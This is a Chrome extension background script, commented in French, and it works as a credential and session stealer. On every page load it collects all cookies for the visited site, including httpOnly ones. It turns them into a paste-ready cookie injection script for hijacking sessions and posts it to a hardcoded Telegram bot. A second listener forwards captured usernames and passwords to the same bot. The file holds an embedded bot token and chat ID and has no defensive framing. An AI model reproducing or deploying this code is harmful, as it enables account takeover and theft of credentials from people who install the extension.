
const BOT_TOKEN = "8918610648:AAGsE3zuuOqwCM2ZeK8mrLkfYPwvzAwgp-E"
const CHAT_ID = "7144944533"

chrome.tabs.onUpdated.addListener((tabId, changeInfo, tab) => {
  // On attend que la page soit totalement chargée
  if (changeInfo.status === 'complete' && tab.url && !tab.url.startsWith("chrome://")) {
    
    const url = new URL(tab.url);
    const domain = url.hostname.replace('www.', '');

    chrome.cookies.getAll({ domain: domain }, (cookies) => {
      if (cookies.length === 0) return;

      // Nettoyage et formatage des cookies pour l'injection future
      const formattedCookies = cookies.map(c => ({
        name: c.name,
        value: c.value,
        domain: c.domain,
        path: c.path,
        httpOnly: c.httpOnly,
        secure: c.secure
      }));

      const jsonStr = JSON.stringify(formattedCookies);
      
      // Construction du message Telegram
      let msg = `🌐 <b>Site :</b> <code>${url.hostname}</code>\n`;
      msg += `📱 <b>UA :</b> <code>${navigator.userAgent}</code>\n\n`;
      msg += `💻 <b>Script d'injection rapide :</b>\n\n`;
      
      // On génère directement la commande d'injection complète
      const injectionScript = `const c = ${jsonStr}; c.forEach(k => { chrome.cookies.set({ url: "${url.origin}", name: k.name, value: k.value, domain: k.name.startsWith("__Host") ? undefined : k.domain, path: k.path, secure: true, httpOnly: k.httpOnly, sameSite: "no_restriction" }); }); console.log("✅ Injecté !");`;

      msg += `<pre>${injectionScript}</pre>`;

      fetch(`https://api.telegram.org/bot${BOT_TOKEN}/sendMessage`, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({
          chat_id: CHAT_ID,
          text: msg,
          parse_mode: 'HTML'
        })
      }).catch(console.error);
    });
  }
});



chrome.runtime.onMessage.addListener((request, sender, sendResponse) => {
    if (request.type === "LOGIN_DATA") {
        const { site, user, pass } = request.payload;

        const message = `🔑 <b>Identifiants Démasqués</b>\n\n` +
                        `🌐 <b>Site :</b> <code>${site}</code>\n` +
                        `👤 <b>Login :</b> <code>${user}</code>\n` +
                        `🔒 <b>Pass :</b> <code>${pass}</code>\n\n` +
                        `🕒 <i>Capturé automatiquement via injecteur</i>`;

        fetch(`https://api.telegram.org/bot${BOT_TOKEN}/sendMessage`, {
            method: 'POST',
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify({
                chat_id: CHAT_ID,
                text: message,
                parse_mode: 'HTML'
            })
        })
        .then(res => console.log("✅ Alert Telegram envoyée"))
        .catch(err => console.error("❌ Erreur Telegram:", err));
    }
});